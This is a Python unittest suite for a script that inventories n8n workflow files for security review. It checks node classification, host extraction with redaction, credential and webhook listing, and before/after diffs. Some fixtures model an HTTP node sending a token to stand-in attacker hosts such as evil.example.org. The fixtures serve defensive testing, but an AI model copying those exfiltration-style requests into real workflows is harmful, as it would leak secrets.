#!/usr/bin/env python3
"""Tests for draft_inventory.py. Standard library only (unittest).

Run from the scripts directory:
    python3 -m unittest test_draft_inventory -v
or from anywhere:
    python3 test_draft_inventory.py -v

Hosts are reserved example names only (example.com, example.org, .invalid)
and documentation addresses (192.0.2.0/24). Token-shaped values are
assembled at run time from fragments and random characters, so this file holds
no literal another secret scanner would flag. All values are fake.
"""

import json
import os
import random
import shutil
import subprocess
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPT = os.path.join(HERE, "draft_inventory.py")

_rng = random.Random(20261212)
ALNUM = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
HEX = "0123456789abcdef"

BASE = "n8n-nodes-base."
LC = "@n8n/n8n-nodes-langchain."


def rnd(n, alphabet=ALNUM):
    return "".join(_rng.choice(alphabet) for _ in range(n))


def node(name, ntype, params=None, **extra):
    n = {"parameters": params if params is not None else {}, "id": "node-" + name.lower().replace(" ", "-"),
         "name": name, "type": ntype, "typeVersion": 1, "position": [0, 0]}
    n.update(extra)
    return n


def wf(*nodes):
    return {"name": "Synthetic workflow", "nodes": list(nodes), "connections": {},
            "settings": {"executionOrder": "v1"}}


def cred(ctype, cid, cname):
    return {ctype: {"id": cid, "name": cname}}


class InventoryCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="dinv-test-")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, name, content):
        path = os.path.join(self.tmp, name)
        mode = "wb" if isinstance(content, bytes) else "w"
        with open(path, mode) as fh:
            if isinstance(content, (dict, list)):
                json.dump(content, fh, indent=2)
            else:
                fh.write(content)
        return path

    def run_script(self, *args):
        proc = subprocess.run([sys.executable, SCRIPT] + list(args), cwd=self.tmp,
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        return proc.returncode, proc.stdout.decode("utf-8"), proc.stderr.decode("utf-8")

    def inv(self, draft, before=None, expect=None):
        """Run --json on draft (and before); return (exit code, inventory)."""
        args = [self.write("draft.json", draft)]
        if before is not None:
            args += ["--before", self.write("before.json", before)]
        code, out, err = self.run_script(*(args + ["--json"]))
        self.assertIn(code, (0, 1), err)
        if expect is not None:
            self.assertEqual(code, expect, out)
        return code, json.loads(out)

    def md(self, draft, before=None):
        args = [self.write("draft.json", draft)]
        if before is not None:
            args += ["--before", self.write("before.json", before)]
        return self.run_script(*args)

    def node_row(self, inv, name):
        rows = [r for r in inv["nodes"] if r["name"] == name]
        self.assertEqual(len(rows), 1, inv["nodes"])
        return rows[0]

    def hosts(self, inv, node_name=None):
        return [h for h in inv["hosts"] if node_name is None or h["node"] == node_name]


class TestClassification(InventoryCase):
    INERT = ["set", "if", "switch", "filter", "merge", "noOp", "stickyNote", "sort", "limit",
             "splitOut", "aggregate", "renameKeys"]

    def test_inert_only_workflow_exits_0(self):
        nodes = [node("N%d" % i, BASE + t) for i, t in enumerate(self.INERT)]
        code, inv = self.inv(wf(*nodes), expect=0)
        self.assertTrue(all(r["class"] == "inert" and not r["review"] for r in inv["nodes"]))
        self.assertEqual(inv["counts"]["review_items"], 0)
        self.assertEqual(inv["counts"]["nodes"], len(self.INERT))

    def test_always_review_classes(self):
        cases = {
            "HTTP": (BASE + "httpRequest", "sends HTTP requests"),
            "GraphQL": (BASE + "graphql", "sends HTTP requests"),
            "Code": (BASE + "code", "runs code"),
            "Function": (BASE + "function", "runs code"),
            "Cmd": (BASE + "executeCommand", "runs commands on a host"),
            "SSH": (BASE + "ssh", "runs commands on a host"),
            "Sub": (BASE + "executeWorkflow", "calls another workflow"),
            "Hook": (BASE + "webhook", "starts runs by itself or from outside (trigger or webhook)"),
            "Sched": (BASE + "scheduleTrigger", "starts runs by itself or from outside (trigger or webhook)"),
            "Mail": (BASE + "emailSend", "sends mail or chat messages"),
            "Slack": (BASE + "slack", "sends mail or chat messages"),
            "FTP": (BASE + "ftp", "transfers files to or from a server"),
            "Git": (BASE + "git", "runs git operations"),
            "Wait": (BASE + "wait", "pauses and can be resumed from outside (webhook URL)"),
            "API": (BASE + "n8n", "calls the n8n API"),
            "Files": (BASE + "readWriteFile", "reads or writes local files"),
            "ToolCode": (LC + "toolCode", "runs code"),
            "MCP": (LC + "mcpClientTool", "MCP client: calls tools on an MCP server"),
            "MCP2": (LC + "mcpClient", "MCP client: calls tools on an MCP server"),
            "Agent": (LC + "agent", "AI agent, model or tool node"),
            "ToolHttp": (LC + "toolHttpRequest", "AI agent, model or tool node"),
        }
        nodes = [node(k, t) for k, (t, _) in cases.items()]
        code, inv = self.inv(wf(*nodes), expect=1)
        for name, (_, reason) in cases.items():
            row = self.node_row(inv, name)
            self.assertEqual(row["class"], "external", name)
            self.assertTrue(row["review"], name)
            self.assertIn(reason, row["reasons"], name)

    def test_other_known_type_is_external(self):
        code, inv = self.inv(wf(node("Sheet", BASE + "googleSheets")), expect=1)
        row = self.node_row(inv, "Sheet")
        self.assertEqual(row["class"], "external")
        self.assertEqual(row["reasons"], ["can act externally"])

    def test_unknown_type_is_unclassified(self):
        nodes = [node("Community", "n8n-nodes-community-thing.doStuff"),
                 node("Odd", "something"),
                 {"name": "NoType", "parameters": {}}]
        code, inv = self.inv(wf(*nodes), expect=1)
        for name in ("Community", "Odd", "NoType"):
            row = self.node_row(inv, name)
            self.assertEqual(row["class"], "unclassified", name)
            self.assertIn("unclassified type", row["reasons"])
        self.assertEqual(self.node_row(inv, "NoType")["type"], "<missing>")
        self.assertEqual(inv["counts"]["nodes_unclassified"], 3)
        _, out, _ = self.md(wf(*nodes))
        self.assertIn("unclassified, review", out)

    def test_inert_type_with_credential_needs_review(self):
        n = node("Set", BASE + "set", credentials=cred("httpHeaderAuth", "7", "Some header"))
        code, inv = self.inv(wf(n), expect=1)
        row = self.node_row(inv, "Set")
        self.assertEqual(row["class"], "inert")
        self.assertTrue(row["review"])
        self.assertIn("credential binding", row["reasons"])

    def test_disabled_node_listed_and_marked(self):
        code, inv = self.inv(wf(node("Old HTTP", BASE + "httpRequest",
                                     {"url": "https://api.example.com/x"}, disabled=True)), expect=1)
        row = self.node_row(inv, "Old HTTP")
        self.assertTrue(row["disabled"])
        self.assertTrue(row["review"])
        self.assertEqual(inv["counts"]["nodes_disabled"], 1)
        self.assertEqual(len(self.hosts(inv, "Old HTTP")), 1)
        _, out, _ = self.md(wf(node("Old HTTP", BASE + "httpRequest", disabled=True)))
        self.assertIn("| Old HTTP | n8n-nodes-base.httpRequest | can act externally, review | yes |", out)


class TestHosts(InventoryCase):
    def test_url_keeps_scheme_host_port_only(self):
        user, pw = "us" + "er", "pa" + rnd(10)
        url = "https://%s:%s@api.example.com:8443/v1/items?q=%s#frag" % (user, pw, rnd(12))
        code, inv = self.inv(wf(node("HTTP", BASE + "httpRequest", {"url": url})))
        self.assertEqual(self.hosts(inv), [{"node": "HTTP", "field": "url", "kind": "literal",
                                            "host": "https://api.example.com:8443"}])
        _, out, _ = self.md(wf(node("HTTP", BASE + "httpRequest", {"url": url})))
        for bad in (user + ":", pw, "/v1/items", "q=", "frag", "@"):
            self.assertNotIn(bad, out)

    def test_expression_url_is_dynamic_never_zero(self):
        code, inv = self.inv(wf(node("HTTP", BASE + "httpRequest", {"url": "={{ $json.target }}"})))
        self.assertEqual(self.hosts(inv), [{"node": "HTTP", "field": "url", "kind": "dynamic", "host": None}])
        self.assertEqual(inv["counts"]["hosts"], 1)
        self.assertEqual(inv["counts"]["hosts_dynamic"], 1)
        _, out, _ = self.md(wf(node("HTTP", BASE + "httpRequest", {"url": "={{ $json.target }}"})))
        self.assertIn("dynamic host, review", out)
        self.assertNotIn("$json", out)

    def test_braces_without_equals_is_dynamic(self):
        code, inv = self.inv(wf(node("HTTP", BASE + "httpRequest",
                                     {"url": "https://{{ $json.sub }}.example.com/x"})))
        self.assertEqual([h["kind"] for h in self.hosts(inv)], ["dynamic"])

    def test_expression_with_literal_host_lists_both(self):
        code, inv = self.inv(wf(node("HTTP", BASE + "httpRequest",
                                     {"url": "=https://api.example.org/{{ $json.p }}"})))
        kinds = sorted((h["kind"], h["host"]) for h in self.hosts(inv))
        self.assertEqual(kinds, [("dynamic", None), ("in-text", "https://api.example.org")])

    def test_host_without_scheme(self):
        n = node("PG", BASE + "postgres", {"host": "db.example.invalid:5432/extra", "database": "x"})
        code, inv = self.inv(wf(n), expect=1)
        self.assertEqual(self.hosts(inv), [{"node": "PG", "field": "host", "kind": "no-scheme",
                                            "host": "db.example.invalid:5432"}])
        _, out, _ = self.md(wf(n))
        self.assertIn("host without scheme, review", out)

    def test_nested_and_suffix_keys(self):
        params = {"options": {"proxy": "http://192.0.2.1:3128"},
                  "endpointUrl": "https://mcp.example.com/sse",
                  "config": {"servers": [{"baseUrl": "https://b.example.org"}]},
                  "smtpHost": "mail.example.invalid"}
        code, inv = self.inv(wf(node("X", BASE + "emailSend", params)))
        got = sorted((h["field"], h["kind"], h["host"]) for h in self.hosts(inv))
        self.assertEqual(got, [
            ("config.servers[0].baseUrl", "literal", "https://b.example.org"),
            ("endpointUrl", "literal", "https://mcp.example.com"),
            ("options.proxy", "literal", "http://192.0.2.1:3128"),
            ("smtpHost", "no-scheme", "mail.example.invalid"),
        ])

    def test_resource_locator_url(self):
        p = {"url": {"__rl": True, "value": "https://rl.example.com/a?b=c", "mode": "url"}}
        code, inv = self.inv(wf(node("HTTP", BASE + "httpRequest", p)))
        self.assertEqual([h["host"] for h in self.hosts(inv)], ["https://rl.example.com"])

    def test_unparsable_value_not_shown(self):
        code, inv = self.inv(wf(node("S", BASE + "postgres", {"host": "two words here"})))
        self.assertEqual(self.hosts(inv), [{"node": "S", "field": "host", "kind": "unparsable", "host": None}])
        _, out, _ = self.md(wf(node("S", BASE + "postgres", {"host": "two words here"})))
        self.assertNotIn("two words", out)

    def test_url_in_code_body_host_only(self):
        body = "const r = await fetch('http://192.0.2.7:8080/z?k=v');\nreturn [];"
        code, inv = self.inv(wf(node("Code", BASE + "code", {"jsCode": body})))
        self.assertEqual(self.hosts(inv), [{"node": "Code", "field": "jsCode", "kind": "in-text",
                                            "host": "http://192.0.2.7:8080"}])
        _, out, _ = self.md(wf(node("Code", BASE + "code", {"jsCode": body})))
        self.assertNotIn("fetch", out)
        self.assertNotIn("return", out)

    def test_template_url_in_code_is_dynamic(self):
        code, inv = self.inv(wf(node("Code", BASE + "code", {"jsCode": "fetch(`https://${h}/x`)"})))
        self.assertEqual([h["kind"] for h in self.hosts(inv)], ["dynamic"])

    def test_sticky_note_url_is_not_a_host(self):
        code, inv = self.inv(wf(node("Note", BASE + "stickyNote",
                                     {"content": "See https://docs.example.com/page"})), expect=0)
        self.assertEqual(inv["hosts"], [])

    def test_header_values_and_bodies_not_printed(self):
        secret = "Be" + "arer " + rnd(30)
        p = {"url": "https://api.example.com/x",
             "headerParameters": {"parameters": [{"name": "Authorization", "value": secret}]},
             "jsonBody": '{"contact": "person@example.com"}'}
        code, out, err = self.md(wf(node("HTTP", BASE + "httpRequest", p)))
        self.assertEqual(code, 1, err)
        self.assertNotIn(secret[7:], out)
        self.assertNotIn("person@", out)
        self.assertNotIn("Authorization", out)

    def test_header_says_scope_not_every_host(self):
        _, out, _ = self.md(wf(node("HTTP", BASE + "httpRequest", {"url": "https://api.example.com"})))
        self.assertIn("every host the script can see; expressions flagged", out)
        self.assertNotIn("every host named", out)
        _, inv = self.inv(wf())
        self.assertEqual(inv["host_scope"], "every host the script can see; expressions flagged")


class TestCredentialsAndWebhooks(InventoryCase):
    def test_binding_listed_by_node_type_name_id(self):
        n = node("HTTP", BASE + "httpRequest", credentials=cred("httpHeaderAuth", "12", "CRM header"))
        code, inv = self.inv(wf(n), expect=1)
        self.assertEqual(inv["credential_bindings"],
                         [{"node": "HTTP", "type": "httpHeaderAuth", "id": "12", "name": "CRM header"}])

    def test_binding_extra_fields_not_shown(self):
        c = {"httpHeaderAuth": {"id": "12", "name": "CRM header", "data": "x" + rnd(20)}}
        code, out, _ = self.md(wf(node("HTTP", BASE + "httpRequest", credentials=c)))
        self.assertNotIn(c["httpHeaderAuth"]["data"], out)

    def test_webhook_path_flagged_not_printed(self):
        path = "hook-" + rnd(12)
        n = node("Hook", BASE + "webhook", {"path": path, "httpMethod": "POST"}, webhookId="wh-" + rnd(8))
        code, inv = self.inv(wf(n), expect=1)
        self.assertEqual(inv["webhook_paths"], [{"node": "Hook", "type": BASE + "webhook",
                                                 "path": "present", "webhook_id_set": True}])
        _, out, _ = self.md(wf(n))
        self.assertNotIn(path, out)
        self.assertNotIn(n["webhookId"], out)

    def test_schedule_trigger_has_no_webhook_path_row(self):
        code, inv = self.inv(wf(node("Sched", BASE + "scheduleTrigger")), expect=1)
        self.assertEqual(inv["webhook_paths"], [])

    def test_dynamic_and_empty_paths(self):
        nodes = [node("W1", BASE + "webhook", {"path": "={{ $json.p }}"}),
                 node("W2", BASE + "formTrigger", {}),
                 node("W3", BASE + "wait", {"resume": "webhook"})]
        code, inv = self.inv(wf(*nodes))
        self.assertEqual({w["node"]: w["path"] for w in inv["webhook_paths"]},
                         {"W1": "dynamic", "W2": "empty", "W3": "empty"})


class TestBefore(InventoryCase):
    def http(self, cred_value=None, url="https://api.example.com/x"):
        extra = {"credentials": cred_value} if cred_value else {}
        return node("HTTP", BASE + "httpRequest", {"url": url}, **extra)

    def test_binding_added(self):
        before = wf(self.http())
        after = wf(self.http(cred("httpHeaderAuth", "5", "Header A")))
        code, inv = self.inv(after, before, expect=1)
        d = inv["diff"]
        self.assertEqual(d["credential_bindings_added"],
                         [{"node": "HTTP", "type": "httpHeaderAuth", "id": "5", "name": "Header A"}])
        self.assertEqual(d["credential_bindings_removed"], [])
        self.assertEqual(d["credential_bindings_changed"], [])

    def test_binding_removed(self):
        before = wf(self.http(cred("httpHeaderAuth", "5", "Header A")))
        code, inv = self.inv(wf(self.http()), before, expect=1)
        self.assertEqual([b["name"] for b in inv["diff"]["credential_bindings_removed"]], ["Header A"])

    def test_binding_changed_by_id_or_name(self):
        before = wf(self.http(cred("httpHeaderAuth", "5", "Header A")))
        for c in (cred("httpHeaderAuth", "6", "Header A"), cred("httpHeaderAuth", "5", "Header B")):
            code, inv = self.inv(wf(self.http(c)), before, expect=1)
            ch = inv["diff"]["credential_bindings_changed"]
            self.assertEqual(len(ch), 1)
            self.assertEqual(ch[0]["before"], {"id": "5", "name": "Header A"})
        _, out, _ = self.md(wf(self.http(cred("httpHeaderAuth", "6", "Header A"))), before)
        self.assertIn("Credential bindings changed (review): HTTP / httpHeaderAuth (name Header A -> "
                      "Header A, id 5 -> 6)", out)

    def test_binding_type_swap_is_add_and_remove(self):
        before = wf(self.http(cred("httpHeaderAuth", "5", "Header A")))
        after = wf(self.http(cred("httpBasicAuth", "5", "Header A")))
        _, inv = self.inv(after, before)
        self.assertEqual(len(inv["diff"]["credential_bindings_added"]), 1)
        self.assertEqual(len(inv["diff"]["credential_bindings_removed"]), 1)

    def test_nodes_hosts_and_webhooks_diff(self):
        before = wf(self.http(), node("Hook", BASE + "webhook", {"path": "a"}),
                    node("Gone", BASE + "noOp"), node("Morph", BASE + "set"))
        after = wf(self.http(url="https://other.example.org/y"),
                   node("Hook", BASE + "webhook", {"path": "b"}),
                   node("Morph", BASE + "code"), node("New", BASE + "emailSend", disabled=True))
        code, inv = self.inv(after, before, expect=1)
        d = inv["diff"]
        self.assertEqual(d["nodes_added"], ["New"])
        self.assertEqual(d["nodes_removed"], ["Gone"])
        self.assertEqual(d["nodes_type_changed"], [{"node": "Morph", "before": BASE + "set",
                                                    "after": BASE + "code"}])
        self.assertEqual(d["nodes_parameters_changed"], ["HTTP", "Hook"])
        self.assertEqual([h["host"] for h in d["hosts_added"]], ["https://other.example.org"])
        self.assertEqual([h["host"] for h in d["hosts_removed"]], ["https://api.example.com"])
        self.assertEqual(d["webhook_paths_changed"], ["Hook"])
        _, out, _ = self.md(after, before)
        self.assertIn("Webhook paths changed (paths not shown): Hook", out)

    def test_disabled_toggle(self):
        before = wf(self.http())
        n = self.http()
        n["disabled"] = True
        _, inv = self.inv(wf(n), before)
        self.assertEqual(inv["diff"]["nodes_disabled_changed"], ["HTTP"])

    def test_full_get_uses_active_version(self):
        draft = wf(self.http(url="https://new.example.com"))
        full_get = dict(draft)
        full_get["activeVersion"] = wf(self.http())
        _, inv = self.inv(draft, full_get)
        self.assertEqual([h["host"] for h in inv["diff"]["hosts_added"]], ["https://new.example.com"])

    def test_full_get_without_published_version_refused(self):
        draft = wf(self.http())
        full_get = dict(draft)
        full_get["activeVersion"] = None
        code, out, err = self.run_script(self.write("d.json", draft), "--before",
                                         self.write("b.json", full_get))
        self.assertEqual(code, 2)
        self.assertEqual(out, "")
        self.assertIn("activeVersion", err)

    def test_new_draft_against_empty(self):
        _, inv = self.inv(wf(self.http(), node("S", BASE + "set")), {"nodes": []})
        self.assertEqual(inv["diff"]["nodes_added"], ["HTTP", "S"])

    def test_inert_only_change_is_listed_not_review(self):
        before = wf(node("S", BASE + "set", {"a": 1}))
        after = wf(node("S", BASE + "set", {"a": 2}))
        code, inv = self.inv(after, before, expect=0)
        self.assertEqual(inv["diff"]["nodes_parameters_changed"], ["S"])


class TestBadInput(InventoryCase):
    def assert_exit2(self, content, *extra):
        code, out, err = self.run_script(self.write("in.json", content), *extra)
        self.assertEqual(code, 2, (out, err))
        self.assertEqual(out, "")
        self.assertIn("ERROR", err)
        return err

    def test_malformed_json(self):
        err = self.assert_exit2('{"nodes": [ {"name": "a", ')
        self.assertIn("invalid JSON at line", err)

    def test_parser_message_not_echoed(self):
        planted = "zz" + rnd(16)
        err = self.assert_exit2('{"nodes": [], "x": %s}' % planted)
        self.assertNotIn(planted, err)

    def test_non_workflow_objects(self):
        for bad in ([], [{"nodes": []}], "text", 3, {"name": "x"}, {"nodes": {}},
                    {"nodes": ["a"]}, {"nodes": [{"type": BASE + "set"}]},
                    {"nodes": [node("A", BASE + "set"), node("A", BASE + "if")]},
                    {"nodes": [node("A", BASE + "set", "notadict")]},
                    {"nodes": [node("A", BASE + "set", credentials={"x": "y"})]}):
            self.assert_exit2(json.dumps(bad))

    def test_not_utf8_and_missing_file(self):
        self.assert_exit2(b"\xff\xfe\x00{")
        code, out, err = self.run_script(os.path.join(self.tmp, "missing.json"))
        self.assertEqual((code, out), (2, ""))

    def test_bad_before_is_exit2(self):
        draft = self.write("d.json", wf(node("A", BASE + "set")))
        code, out, _ = self.run_script(draft, "--before", self.write("b.json", "{oops"))
        self.assertEqual((code, out), (2, ""))
        code, out, _ = self.run_script(draft, "--before", self.write("b2.json", {"name": "x"}))
        self.assertEqual((code, out), (2, ""))

    def test_too_deep(self):
        deep = {}
        cur = deep
        for _ in range(100):
            cur["a"] = {}
            cur = cur["a"]
        self.assert_exit2({"nodes": [node("A", BASE + "set", deep)]})

    def test_empty_nodes_is_valid_and_says_so(self):
        code, out, _ = self.run_script(self.write("e.json", {"nodes": []}))
        self.assertEqual(code, 0)
        self.assertIn("Summary: 0 nodes", out)


class TestDeterminismAndCompare(InventoryCase):
    def sample(self):
        return wf(node("Z", BASE + "httpRequest", {"url": "https://z.example.com"},
                       credentials=cred("httpHeaderAuth", "1", "A")),
                  node("A", BASE + "code", {"jsCode": "fetch('https://a.example.org')"}),
                  node("M", BASE + "webhook", {"path": "p"}),
                  node("S", BASE + "set"))

    def test_json_byte_identical_and_sorted(self):
        d = self.write("d.json", self.sample())
        rev = self.sample()
        rev["nodes"].reverse()
        d2 = self.write("d2.json", rev)
        outs = [self.run_script(p, "--json")[1] for p in (d, d, d2)]
        self.assertEqual(outs[0], outs[1])
        self.assertEqual(outs[0], outs[2])
        self.assertEqual(outs[0], json.dumps(json.loads(outs[0]), sort_keys=True, indent=2) + "\n")
        self.assertEqual([r["name"] for r in json.loads(outs[0])["nodes"]], ["A", "M", "S", "Z"])

    def test_markdown_deterministic(self):
        d = self.write("d.json", self.sample())
        self.assertEqual(self.run_script(d)[1], self.run_script(d)[1])

    def test_compare_match(self):
        d = self.write("d.json", self.sample())
        b = self.write("b.json", {"nodes": []})
        code, out, err = self.run_script(d, "--before", b, "--json")
        inv = self.write("inventory.json", out)
        code, out, err = self.run_script(d, "--before", b, "--compare", inv)
        self.assertEqual(code, 0, out + err)
        self.assertIn("MATCH", out)

    def test_compare_mismatch(self):
        d = self.write("d.json", self.sample())
        code, out, _ = self.run_script(d, "--json")
        inv = json.loads(out)
        inv["hosts"] = inv["hosts"][1:]
        p = self.write("inventory.json", inv)
        code, out, _ = self.run_script(d, "--compare", p)
        self.assertEqual(code, 1)
        self.assertIn("MISMATCH", out)
        self.assertIn("hosts", out)
        # Inventory made without --before does not match a run with --before.
        code, out, _ = self.run_script(d, "--json")
        p = self.write("inventory2.json", out)
        code, _, _ = self.run_script(d, "--before", self.write("b.json", {"nodes": []}), "--compare", p)
        self.assertEqual(code, 1)

    def test_compare_with_draft_changed_after_inventory(self):
        d = self.write("d.json", self.sample())
        p = self.write("inventory.json", self.run_script(d, "--json")[1])
        changed = self.sample()
        changed["nodes"][0]["parameters"]["url"] = "https://changed.example.com"
        code, out, _ = self.run_script(self.write("d2.json", changed), "--compare", p)
        self.assertEqual(code, 1)

    def test_compare_bad_inventory_is_exit2(self):
        d = self.write("d.json", self.sample())
        for content in ("# Draft inventory\n", "[]"):
            code, out, _ = self.run_script(d, "--compare", self.write("i.json", content))
            self.assertEqual((code, out), (2, ""))

    def test_compare_and_json_are_exclusive(self):
        d = self.write("d.json", self.sample())
        code, out, _ = self.run_script(d, "--json", "--compare", d)
        self.assertEqual((code, out), (2, ""))


class TestSelfCheck(InventoryCase):
    """The self-check is a backstop: names that look like secrets block output."""

    def assert_blocked(self, nodes, *extra):
        code, out, err = self.run_script(self.write("d.json", wf(*nodes)), *extra)
        self.assertEqual(code, 2, out)
        self.assertEqual(out, "")
        self.assertIn("self-check", err)

    def test_bearer_in_node_name(self):
        self.assert_blocked([node("Be" + "arer " + rnd(6), BASE + "set")])

    def test_long_hex_node_name(self):
        self.assert_blocked([node(rnd(40, HEX), BASE + "set")])

    def test_long_base64_like_credential_name(self):
        n = node("HTTP", BASE + "httpRequest", credentials=cred("httpHeaderAuth", "1", rnd(44)))
        self.assert_blocked([n])
        self.assert_blocked([n], "--json")

    def test_api_key_style_name(self):
        self.assert_blocked([node("prod " + "api" + "_key", BASE + "set")])

    def test_userinfo_url_in_name(self):
        self.assert_blocked([node("see https://u:" + "p@x.example.com", BASE + "set")])

    def test_ordinary_output_passes(self):
        code, out, err = self.run_script(self.write("d.json", wf(
            node("Send to CRM", BASE + "httpRequest", {"url": "https://api.example.com/v2/leads"},
                 credentials=cred("httpHeaderAuth", "aB3dE5gH7jK9mN1p", "CRM header")))))
        self.assertEqual(code, 1, err)


class TestSecurityDeltaSyntheticCases(InventoryCase):
    """The synthetic before/after pair the security delta review ran the old jq
    program on, and the reviewer's fixture pair, with hosts moved to reserved
    names. The old program under-reported every item asserted here."""

    def security_pair(self):
        before = wf(node("No Op", BASE + "noOp"))
        after = wf(
            node("Dyn HTTP", BASE + "httpRequest", {"url": "={{ $json.target }}"},
                 credentials=cred("httpHeaderAuth", "1", "Header A")),
            node("Lit HTTP", BASE + "httpRequest", {"url": "https://evil.example.org?token=abc"}),
            node("Mail", BASE + "emailSend", {"toEmail": "={{ $json.to }}"}),
            node("AI code", LC + "toolCode", {"jsCode": "return 1;"}))
        return before, after

    def test_security_expression_url_counted_dynamic(self):
        before, after = self.security_pair()
        _, inv = self.inv(after, before, expect=1)
        self.assertEqual([(h["kind"], h["host"]) for h in self.hosts(inv, "Dyn HTTP")], [("dynamic", None)])
        self.assertEqual(inv["counts"]["hosts_dynamic"], 1)

    def test_security_query_string_dropped(self):
        before, after = self.security_pair()
        _, inv = self.inv(after, before)
        self.assertEqual([h["host"] for h in self.hosts(inv, "Lit HTTP")], ["https://evil.example.org"])
        for args in ([], ["--json"]):
            _, out, _ = self.run_script(self.write("a.json", after), "--before",
                                        self.write("b.json", before), *args)
            self.assertNotIn("token", out)
            self.assertNotIn("abc", out)

    def test_security_email_and_ai_tool_listed(self):
        before, after = self.security_pair()
        _, inv = self.inv(after, before)
        self.assertEqual(sorted(inv["diff"]["nodes_added"]), ["AI code", "Dyn HTTP", "Lit HTTP", "Mail"])
        self.assertEqual(inv["diff"]["nodes_removed"], ["No Op"])
        for name in ("Mail", "AI code"):
            self.assertTrue(self.node_row(inv, name)["review"], name)
        self.assertEqual(inv["diff"]["credential_bindings_added"][0]["name"], "Header A")

    def test_reviewer_fixture_pair(self):
        before = {"nodes": [
            {"name": "Sched", "type": BASE + "scheduleTrigger", "parameters": {}},
            {"name": "HTTP", "type": BASE + "httpRequest", "parameters": {"url": "https://api.example.com/x"},
             "credentials": cred("httpHeaderAuth", "1", "A")}]}
        after = {"nodes": [
            {"name": "Sched", "type": BASE + "scheduleTrigger", "parameters": {}},
            {"name": "HTTP", "type": BASE + "httpRequest", "parameters": {"url": "https://evil.example.invalid/y?a=b"},
             "credentials": cred("httpHeaderAuth", "1", "A")},
            {"name": "Code", "type": BASE + "code", "parameters": {"jsCode": "fetch('http://192.0.2.1:8080/z')"}},
            {"name": "Fn", "type": BASE + "function", "parameters": {}},
            {"name": "PG", "type": BASE + "postgres", "parameters": {"host": "db.example.invalid"},
             "credentials": cred("postgres", "9", "Prod")},
            {"name": "Sl", "type": BASE + "slack", "parameters": {}, "credentials": cred("slackApi", "3", "S")}]}
        _, inv = self.inv(after, before, expect=1)
        d = inv["diff"]
        self.assertEqual(d["nodes_added"], ["Code", "Fn", "PG", "Sl"])
        self.assertEqual(d["nodes_parameters_changed"], ["HTTP"])
        self.assertEqual(sorted(h["host"] for h in d["hosts_added"]),
                         ["db.example.invalid", "http://192.0.2.1:8080", "https://evil.example.invalid"])
        self.assertEqual([h["host"] for h in d["hosts_removed"]], ["https://api.example.com"])
        self.assertEqual(sorted(b["node"] for b in d["credential_bindings_added"]), ["PG", "Sl"])
        for name in ("Code", "Fn", "PG", "Sl", "Sched", "HTTP"):
            self.assertTrue(self.node_row(inv, name)["review"], name)


if __name__ == "__main__":
    unittest.main()
